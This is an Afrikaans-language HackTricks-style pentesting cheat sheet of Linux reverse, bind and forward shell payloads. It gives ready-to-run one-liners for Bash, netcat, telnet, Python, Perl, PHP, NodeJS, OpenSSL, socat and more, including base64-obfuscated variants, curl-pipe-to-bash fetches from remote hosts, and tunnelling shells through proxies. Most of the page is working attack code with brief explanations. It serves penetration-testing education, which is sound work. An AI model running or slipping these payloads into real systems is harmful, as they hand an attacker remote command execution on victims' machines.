# <span class="translation-source-anchor" id="shells---linux"></span>Dop - Linux

{{#include ../../banners/hacktricks-training.md}}

**As jy vrae oor enige van hierdie doppe het, kan jy dit nagaan met** [**https://explainshell.com/**](https://explainshell.com/).<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="full-tty"></span>Volledige TTY

**Sodra jy ’n omgekeerde dop verkry het**[ **lees hierdie bladsy om ’n volledige TTY te kry**](full-ttys.md).

Die basiese loonvragte vir omgekeerde doppe wat hieronder versamel is, word ook in die HighOn.Coffee- en PayloadsAllTheThings-bedrogvelle gedokumenteer; bevestig dat die nodige interpreteerder en nutsprogramme op die teiken beskikbaar is voordat jy een kies.<sup>[[1]](#references)[[4]](#references)</sup>

## Bash | sh

```bash
curl https://reverse-shell.sh/1.1.1.1:3000 | bash
bash -i >& /dev/tcp/<ATTACKER-IP>/<PORT> 0>&1
bash -i >& /dev/udp/127.0.0.1/4242 0>&1 #UDP
0<&196;exec 196<>/dev/tcp/<ATTACKER-IP>/<PORT>; sh <&196 >&196 2>&196
exec 5<>/dev/tcp/<ATTACKER-IP>/<PORT>; while read line 0<&5; do $line 2>&5 >&5; done

#Short and bypass (credits to Dikline)
(sh)0>/dev/tcp/10.10.10.10/9091
#after getting the previous shell to get the output to execute
exec >&0
```

Onthou om ook met ander doppe te kyk: sh, ash, bsh, csh, ksh, zsh, pdksh, tcsh en bash.

### <span class="translation-source-anchor" id="symbol-safe-shell"></span>Dop wat simbole veilig hanteer

```bash
#If you need a more stable connection do:
bash -c 'bash -i >& /dev/tcp/<ATTACKER-IP>/<PORT> 0>&1'

#Stealthier method
#B64 encode the shell like: echo "bash -c 'bash -i >& /dev/tcp/10.8.4.185/4444 0>&1'" | base64 -w0
echo bm9odXAgYmFzaCAtYyAnYmFzaCAtaSA+JiAvZGV2L3RjcC8xMC44LjQuMTg1LzQ0NDQgMD4mMScK | base64 -d | bash 2>/dev/null
```

#### <span class="translation-source-anchor" id="shell-explanation"></span>Verduideliking van die dop

Die volgende punte som Bash se gedokumenteerde gedrag vir interaktiewe gebruik en herleiding op:<sup>[[10]](#references)[[11]](#references)</sup>

1. **`bash -i`**: Hierdie deel van die opdrag begin ’n interaktiewe (`-i`) Bash-dop.
2. **`>&`**: Hierdie deel van die opdrag is ’n kort notasie vir **die herleiding van beide standaardafvoer** (`stdout`) en **standaardfout** (`stderr`) na dieselfde **bestemming**.
3. **`/dev/tcp/<ATTACKER-IP>/<PORT>`**: Dit is ’n spesiale lêer wat **’n TCP-verbinding met die gespesifiseerde IP-adres en poort verteenwoordig**.
   - Deur **die afvoer- en foutstrome na hierdie lêer te herlei**, stuur die opdrag effektief die afvoer van die interaktiewe dop-sessie na die aanvaller se masjien.
4. **`0>&1`**: Hierdie deel van die opdrag **herlei standaardinvoer (`stdin`) na dieselfde bestemming as standaardafvoer (`stdout`)**.

### <span class="translation-source-anchor" id="create-in-file-and-execute"></span>Skep in ’n lêer en voer uit

```bash
echo -e '#!/bin/bash\nbash -i >& /dev/tcp/1<ATTACKER-IP>/<PORT> 0>&1' > /tmp/sh.sh; bash /tmp/sh.sh;
wget http://<IP attacker>/shell.sh -P /tmp; chmod +x /tmp/shell.sh; /tmp/shell.sh
```

## <span class="translation-source-anchor" id="forward-shell"></span>Aanwaartse dop

Wanneer RCE beskikbaar is, maar ’n omgekeerde dop deur ’n brandmuur, NAT of uitgaande filtrering geblokkeer word, kan ’n aanwaartse dop oor die RCE-kanaal ’n semi-interaktiewe sessie bied.<sup>[[12]](#references)</sup>

’n Aanbevole hulpmiddel hiervoor is [toboggan](https://github.com/n3rada/toboggan.git), wat ’n primitief vir opdraguitvoering in ’n interaktiewe sessie omskep.<sup>[[12]](#references)</sup>

Om toboggan te gebruik, skep ’n Python-module wat by die RCE-konteks van jou teikenstelsel pas; sy module-koppelvlak vereis ’n funksie `execute(command, timeout)` wat die afvoer van die opdrag teruggee.<sup>[[12]](#references)</sup> Byvoorbeeld, ’n module genaamd `nix.py` kan soos volg gestruktureer word:

```python3
import jwt
import httpx

def execute(command: str, timeout: float = None) -> str:
    # Generate JWT Token embedding the command, using space-to-${IFS} substitution for command execution
    token = jwt.encode(
        {"cmd": command.replace(" ", "${IFS}")}, "!rLsQaHs#*&L7%F24zEUnWZ8AeMu7^", algorithm="HS256"
    )

    response = httpx.get(
        url="https://vulnerable.io:3200",
        headers={"Authorization": f"Bearer {token}"},
        timeout=timeout,
        # ||BURP||
        verify=False,
    )

    # Check if the request was successful
    response.raise_for_status()

    return response.text
```

Voer die module uit met toboggan se huidige opdragreëlformaat:<sup>[[12]](#references)</sup>

```shell
toboggan nix.py
```

Dit begin die interaktiewe sessie. Gebruik vir die ingeboude Burp Suite-agterkant `toboggan --request burp_request.xml`; gebruik vir ’n opdrag-omhulsel-agterkant `toboggan --exec-wrapper '<command_template>'`.<sup>[[12]](#references)</sup>

Nog ’n moontlikheid is die `IppSec`-implementering van ’n aanwaartse dop [**https://github.com/IppSec/forward-shell**](https://github.com/IppSec/forward-shell).<sup>[[13]](#references)</sup>

Jy moet die volgende dele wysig:<sup>[[13]](#references)</sup>

- Die URL van die kwesbare gasheer
- Die voor- en agtervoegsel van jou loonvrag (indien enige)
- Die manier waarop die loonvrag gestuur word (opskrifte? data? bykomende inligting?)

Dan kan jy **opdragte stuur** of die **`upgrade`-opdrag** gebruik om ’n volledige PTY te kry; die implementering peil die uitvoer met ’n benaderde interval van 1,3 sekondes.<sup>[[13]](#references)</sup>

## Netcat

```bash
nc -e /bin/sh <ATTACKER-IP> <PORT>
nc <ATTACKER-IP> <PORT> | /bin/sh #Blind
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <ATTACKER-IP> <PORT> >/tmp/f
nc <ATTACKER-IP> <PORT1>| /bin/bash | nc <ATTACKER-IP> <PORT2>
rm -f /tmp/bkpipe;mknod /tmp/bkpipe p;/bin/sh 0</tmp/bkpipe | nc <ATTACKER-IP> <PORT> 1>/tmp/bkpipe
```

## BusyBox

BusyBox kombineer baie nutsprogramme in een klein uitvoerbare lêer en is algemeen op klein of ingebedde Linux-stelsels. As daar nie ’n selfstandige `nc` is nie, kyk of BusyBox dit beskikbaar stel:<sup>[[8]](#references)[[19]](#references)</sup>

```bash
busybox --list-full | grep -E '(^|/)nc$'
busybox nc <ATTACKER-IP> <PORT> -e /bin/sh
busybox nc <ATTACKER-IP> <PORT> -e sh
```

As `busybox nc` bestaan, maar interaktiewe uitvoering onbetroubaar is, pas die FIFO-patroon uit die `nc`-afdeling by daardie applet aan:<sup>[[2]](#references)[[8]](#references)</sup>

```bash
rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|busybox nc <ATTACKER-IP> <PORT> >/tmp/f
```

## gsocket

Raadpleeg die amptelike ontplooiingsinstruksies by [https://www.gsocket.io/deploy/](https://www.gsocket.io/deploy/).<sup>[[14]](#references)</sup>

```bash
bash -c "$(curl -fsSL gsocket.io/x)"
```

## Telnet

```bash
telnet <ATTACKER-IP> <PORT> | /bin/sh #Blind
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|telnet <ATTACKER-IP> <PORT> >/tmp/f
telnet <ATTACKER-IP> <PORT> | /bin/bash | telnet <ATTACKER-IP> <PORT>
rm -f /tmp/bkpipe;mknod /tmp/bkpipe p;/bin/sh 0</tmp/bkpipe | telnet <ATTACKER-IP> <PORT> 1>/tmp/bkpipe
```

## Whois

**Aanvaller**

```bash
while true; do nc -l <port>; done
```

Gebruik dieselfde Enter/CTRL+D-invoervolgorde wat in die Whois-afdeling beskryf word.<sup>[[3]](#references)</sup>

**Slagoffer**

```bash
export X=Connected; while true; do X=`eval $(whois -h <IP> -p <Port> "Output: $X")`; sleep 1; done
```

## Python

```bash
#Linux
export RHOST="127.0.0.1";export RPORT=12345;python -c 'import sys,socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/sh")'
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
#IPv6
python -c 'import socket,subprocess,os,pty;s=socket.socket(socket.AF_INET6,socket.SOCK_STREAM);s.connect(("dead:beef:2::125c",4343,0,2));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=pty.spawn("/bin/sh");'
```

## Perl

```bash
perl -e 'use Socket;$i="<ATTACKER-IP>";$p=80;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,"[IPADDR]:[PORT]");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'
```

## Ruby

```bash
ruby -rsocket -e'f=TCPSocket.open("10.0.0.1",1234).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
ruby -rsocket -e 'exit if fork;c=TCPSocket.new("[IPADDR]","[PORT]");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'
```

## PHP

```php
// Using 'exec' is the most common method, but assumes that the file descriptor will be 3.
// Using this method may lead to instances where the connection reaches out to the listener and then closes.
php -r '$sock=fsockopen("10.0.0.1",1234);exec("/bin/sh -i <&3 >&3 2>&3");'

// Using 'proc_open' makes no assumptions about what the file descriptor will be.
// See https://security.stackexchange.com/a/198944 for more information
<?php $sock=fsockopen("10.0.0.1",1234);$proc=proc_open("/bin/sh -i",array(0=>$sock, 1=>$sock, 2=>$sock), $pipes); ?>

<?php exec("/bin/bash -c 'bash -i >/dev/tcp/10.10.14.8/4444 0>&1'"); ?>
```

## Java

```bash
r = Runtime.getRuntime()
p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/ATTACKING-IP/80;cat <&5 | while read line; do \$line 2>&5 >&5; done"] as String[])
p.waitFor()
```

## Ncat

```bash
victim> ncat <ip> <port,eg.443> --ssl  -c  "bash -i 2>&1"
attacker> ncat -l <port,eg.443> --ssl
```

### <span class="translation-source-anchor" id="through-an-explicit-outbound-proxy"></span>Deur ’n uitdruklike uitgaande instaanbediener

As die teiken ’n HTTP-`CONNECT`- of SOCKS-instaanbediener kan bereik, maar nie ’n direkte TCP-verbinding met die luisteraar kan open nie, gebruik **Ncat** in verbindingsmodus. Die instaanbediener moet ’n tonnel na die luisteraar se gasheer en poort toelaat; `CONNECT` stuur eers ná opstelling grepe aan, dus is ’n gewone dop **nie** HTTP-verkeer nie en word dit ook nie geënkripteer bloot omdat dit ’n HTTP-instaanbediener gebruik nie.<sup>[[20]](#references)[[21]](#references)[[22]](#references)</sup>

```bash
# Attacker: expose a listener reachable from the proxy
ncat -l 443

# Target: HTTP CONNECT proxy (default proxy type)
ncat --proxy <PROXY_HOST>:<PROXY_PORT> --proxy-type http --exec "/bin/sh -i" <ATTACKER_HOST> 443

# Target: use this instead for a SOCKS5 proxy
ncat --proxy <PROXY_HOST>:<PROXY_PORT> --proxy-type socks5 --exec "/bin/sh -i" <ATTACKER_HOST> 443
```

Vir ’n geverifieerde instaanbediener aanvaar Ncat `--proxy-auth` of `NCAT_PROXY_AUTH` (laasgenoemde voorkom dat aanmeldbesonderhede in opdragargumente geplaas word).<sup>[[23]](#references)</sup> Bestemmingsgasheername word by verstek deur die instaanbediener opgelos; gebruik `--proxy-dns local` slegs wanneer plaaslike naamoplossing nodig is.<sup>[[23]](#references)</sup> As die instaanbediener TLS of toepassingsprotokolle buiten `CONNECT` afdwing, gebruik ’n geskikte geënkripteerde vervoer eerder as om aan te neem dat poort 443 ’n rou dop verbloem; sien [tonneling en poortaanstuur](../tunneling-and-port-forwarding.md) vir WebSocket-gebaseerde vervoer.<sup>[[22]](#references)[[24]](#references)</sup>

## Golang

```bash
echo 'package main;import"os/exec";import"net";func main(){c,_:=net.Dial("tcp","192.168.0.134:8080");cmd:=exec.Command("/bin/sh");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}' > /tmp/t.go && go run /tmp/t.go && rm /tmp/t.go
```

## Lua

```bash
#Linux
lua -e "require('socket');require('os');t=socket.tcp();t:connect('10.0.0.1','1234');os.execute('/bin/sh -i <&3 >&3 2>&3');"
#Windows & Linux
lua5.1 -e 'local host, port = "127.0.0.1", 4444 local socket = require("socket") local tcp = socket.tcp() local io = require("io") tcp:connect(host, port); while true do local cmd, status, partial = tcp:receive() local f = io.popen(cmd, 'r') local s = f:read("*a") f:close() tcp:send(s) if status == "closed" then break end end tcp:close()'
```

## NodeJS

```javascript
(function(){
    var net = require("net"),
        cp = require("child_process"),
        sh = cp.spawn("/bin/sh", []);
    var client = new net.Socket();
    client.connect(8080, "10.17.26.64", function(){
        client.pipe(sh.stdin);
        sh.stdout.pipe(client);
        sh.stderr.pipe(client);
    });
    return /a/; // Prevents the Node.js application form crashing
})();


or

require('child_process').exec('nc -e /bin/sh [IPADDR] [PORT]')
require('child_process').exec("bash -c 'bash -i >& /dev/tcp/10.10.14.2/6767 0>&1'")

or

-var x = global.process.mainModule.require
-x('child_process').exec('nc [IPADDR] [PORT] -e /bin/bash')

or

// If you get to the constructor of a function you can define and execute another function inside a string
"".sub.constructor("console.log(global.process.mainModule.constructor._load(\"child_process\").execSync(\"id\").toString())")()
"".__proto__.constructor.constructor("console.log(global.process.mainModule.constructor._load(\"child_process\").execSync(\"id\").toString())")()


or

// Abuse this syntax to get a reverse shell
var fs = this.process.binding('fs');
var fs = process.binding('fs');

or

https://gitlab.com/0x4ndr3/blog/blob/master/JSgen/JSgen.py
```

## <span class="translation-source-anchor" id="zsh-built-in-tcp"></span>Zsh (ingeboude TCP)

```bash
# Requires no external binaries; leverages zsh/net/tcp module
zsh -c 'zmodload zsh/net/tcp; ztcp <ATTACKER-IP> <PORT>; zsh -i <&$REPLY >&$REPLY 2>&$REPLY'
```

## Rustcat (rcat)

[https://github.com/robiot/rustcat](https://github.com/robiot/rustcat) – ’n moderne netcat-agtige luisteraar, geskryf in Rust.<sup>[[5]](#references)</sup>

```bash
# Attacker – interactive listener with history & tab-completion
rcat listen -ib 55600

# Victim – download a Linux release binary and connect back with /bin/bash
curl -L https://github.com/robiot/rustcat/releases/download/v3.0.0/rcat-v3.0.0-linux-x86_64 -o /tmp/rcat \
  && chmod +x /tmp/rcat \
  && /tmp/rcat connect -s /bin/bash <ATTACKER-IP> 55600
```

Kenmerke wat deur die projek gedokumenteer word, sluit in:<sup>[[5]](#references)</sup>
- Opdraggeskiedenis en oortjievoltooiing in interaktiewe modus
- `-s` om die dopuitvoerbare lêer te kies wat deur `connect` gebruik word

## pwncat-cs

As jy reeds **enige rou omgekeerde dop** het, maar ’n luisteraar wil hê wat ’n bruikbaarder sessie kan opstel, kan `pwncat-cs` die verbinding hanteer en ’n afgeleë PTY probeer opstel.<sup>[[7]](#references)</sup>

```bash
# Attacker - catch a plain reverse shell and auto-upgrade it when possible
python3 -m pip install --user pwncat-cs
pwncat-cs -lp 4444

# Victim - reuse any payload from this page
bash -c 'bash -i >& /dev/tcp/<ATTACKER-IP>/4444 0>&1'
```

Dit ondersteun ook **geënkripteerde** `ssl-bind`- en `ssl-connect`-kanale, sodat jy dit met `ncat --ssl`- of `socat OPENSSL:`-ladingkode kan kombineer wanneer jy enkripsie vir die vervoer nodig het.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="revsh-encrypted--pivot-ready"></span>revsh (geënkripteer en gereed vir pivoting)

`revsh` is ’n klein C-kliënt/bediener wat ’n volledige TTY oor ’n **geënkripteerde Diffie-Hellman-tonnel** bied en opsioneel ’n **TUN/TAP** -koppelvlak kan koppel vir omgekeerde VPN-agtige pivoting.<sup>[[6]](#references)</sup>

```bash
# Build after preparing the OpenSSL dependency as described in the repository README
git clone https://github.com/emptymonkey/revsh && cd revsh && make

# Attacker – controller/listener on 443
revsh -c 0.0.0.0:443

# Victim – reverse shell over the encrypted tunnel
./revsh <ATTACKER-IP>:443
```

Nuttige vlae wat deur `revsh` gedokumenteer word, sluit in:<sup>[[6]](#references)</sup>
- `-b`: bind-dopmodus (aktiveer dit aan albei kante)
- `-D [LHOST:]LPORT` of `-B [RHOST:]RPORT`: dinamiese SOCKS 4/4a/5-aanstuur
- `-x`: deaktiveer outomatiese opstelling van instaanbedieners, insluitend die verstek-TUN/TAP-opstelling

Die geënkripteerde tonnel voorkom dat dopverkeer as gewone teks blootgestel word, maar omseil nie op sigself netwerkbeleid nie.<sup>[[6]](#references)</sup>

## OpenSSL

Hierdie afdeling gebruik OpenSSL se `req`-, `s_server`- en `s_client`-opdragte om ’n sertifikaat te skep en ’n dop oor TLS te dra.<sup>[[15]](#references)[[16]](#references)[[17]](#references)</sup>

Die aanvaller (Kali)

```bash
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes #Generate certificate
openssl s_server -quiet -key key.pem -cert cert.pem -port <l_port>
```

Die slagoffer

```bash
#Linux - one-port TLS shell using a named pipe
mkfifo /tmp/.s; /bin/sh -i </tmp/.s 2>&1 | openssl s_client -quiet -connect <ATTACKER_IP>:<PORT> >/tmp/.s; rm /tmp/.s

#If the target needs SNI / hostname validation to blend with a fronted TLS service
mkfifo /tmp/.s; /bin/sh -i </tmp/.s 2>&1 | openssl s_client -quiet -servername <DOMAIN> -verify_return_error -verify_hostname <DOMAIN> -connect <ATTACKER_IP>:<PORT> >/tmp/.s; rm /tmp/.s
```

Jy kan steeds die klassieke **twee-luisteraars** -patroon gebruik wanneer jy invoer- en uitvoerkanale geskei wil hou.<sup>[[16]](#references)[[17]](#references)</sup>

```bash
#Linux
openssl s_client -quiet -connect <ATTACKER_IP>:<PORT1>|/bin/bash|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>

#Windows
openssl.exe s_client -quiet -connect <ATTACKER_IP>:<PORT1>|cmd.exe|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>
```

## **Socat**

[https://github.com/andrew-d/static-binaries](https://github.com/andrew-d/static-binaries)

### <span class="translation-source-anchor" id="bind-shell"></span>Bind-dop

```bash
victim> socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP:<victim_ip>:1337
```

### <span class="translation-source-anchor" id="reverse-shell"></span>Omgekeerde dop

```bash
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim> socat TCP4:<attackers_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

## Awk

```bash
awk 'BEGIN {s = "/inet/tcp/0/<IP>/<PORT>"; while(42) { do{ printf "shell>" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != "exit") close(s); }}' /dev/null
```

## <span class="translation-source-anchor" id="finger"></span>Vinger

**Aanvaller**

```bash
while true; do nc -l 79; done
```

Om die opdrag te stuur, skryf dit neer, druk Enter en druk CTRL+D (om STDIN te stop).<sup>[[3]](#references)</sup>

**Slagoffer**

```bash
export X=Connected; while true; do X=`eval $(finger "$X"@<IP> 2> /dev/null')`; sleep 1; done

export X=Connected; while true; do X=`eval $(finger "$X"@<IP> 2> /dev/null | grep '!'|sed 's/^!//')`; sleep 1; done
```

## Gawk

```bash
#!/usr/bin/gawk -f

BEGIN {
        Port    =       8080
        Prompt  =       "bkd> "

        Service = "/inet/tcp/" Port "/0/0"
        while (1) {
                do {
                        printf Prompt |& Service
                        Service |& getline cmd
                        if (cmd) {
                                while ((cmd |& getline) > 0)
                                        print $0 |& Service
                                close(cmd)
                        }
                } while (cmd != "exit")
                close(Service)
        }
}
```

## Xterm

Dit sal probeer om op poort 6001 aan jou stelsel te koppel.<sup>[[2]](#references)</sup>

```bash
xterm -display 10.0.0.1:1
```

Om die terugverbinding-dop op te vang, gebruik ’n X-bediener wat op poort 6001 luister, soos hieronder getoon.<sup>[[2]](#references)</sup>

```bash
# Authorize host
xhost +targetip
# Listen
Xnest :1
```

## Groovy

deur [frohoff](https://gist.github.com/frohoff/fed1ffaab9b9beeb1c76). LET WEL: Die Java-terugverbinding-dop werk ook vir Groovy.<sup>[[18]](#references)</sup>

```bash
String host="localhost";
int port=8044;
String cmd="cmd.exe";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Terugverbinding-dop-cheat sheet: PHP, ASP, Netcat, Bash en Python](https://highon.coffee/blog/reverse-shell-cheat-sheet/)
- [2] [Terugverbinding-dop-cheat sheet](https://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet)
- [3] [Whois en Finger vir terugverbinding-doppe gebruik](https://tcm1911.github.io/posts/whois-and-finger-reverse-shell/)
- [4] [PayloadsAllTheThings - Cheat sheet vir terugverbinding-doppe](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)
- [5] [rustcat - Die moderne poortluisteraar en terugverbinding-dop](https://github.com/robiot/rustcat)
- [6] [revsh - ’n Terugverbinding-dop met terminaalondersteuning, datatonnelering en gevorderde pivot-vermoëns](https://github.com/emptymonkey/revsh)
- [7] [pwncat (pwncat-cs) - platform vir na-uitbuiting](https://github.com/calebstewart/pwncat)
- [8] [busybox | GTFOBins](https://gtfobins.org/gtfobins/busybox/)
- [9] [explainshell.com](https://explainshell.com/)
- [10] [Bash-verwysingshandleiding: Herleidings](https://www.gnu.org/s/bash/manual/html_node/Redirections.html)
- [11] [Bash-verwysingshandleiding: Bash aanroep](https://www.gnu.org/software/bash/manual/html_node/Invoking-Bash.html)
- [12] [toboggan](https://github.com/n3rada/toboggan)
- [13] [forward-shell](https://github.com/IppSec/forward-shell)
- [14] [Globale Socket-ontplooiingsinstruksies](https://www.gsocket.io/deploy/)
- [15] [openssl-req](https://docs.openssl.org/4.0/man1/openssl-req/)
- [16] [openssl-s_server](https://docs.openssl.org/master/man1/openssl-s_server/)
- [17] [openssl-s_client](https://docs.openssl.org/master/man1/openssl-s_client/)
- [18] [Suiwer Groovy/Java-terugwaartse dop](https://gist.github.com/frohoff/fed1ffaab9b9beeb1c76)
- [19] [BusyBox](https://busybox.net/about.html)
- [20] [Ncat-instaanbediener](https://nmap.org/ncat/guide/ncat-proxy.html)
- [21] [Ncat-opdraguitvoering](https://nmap.org/ncat/guide/ncat-exec.html)
- [22] [RFC 9110: CONNECT](https://www.rfc-editor.org/rfc/rfc9110.html#section-9.3.6)
- [23] [Ncat-verwysingsgids](https://nmap.org/book/ncat-man.html)
- [24] [wstunnel-LEESMY](https://github.com/erebe/wstunnel/blob/main/README.md)

{{#include ../../banners/hacktricks-training.md}}
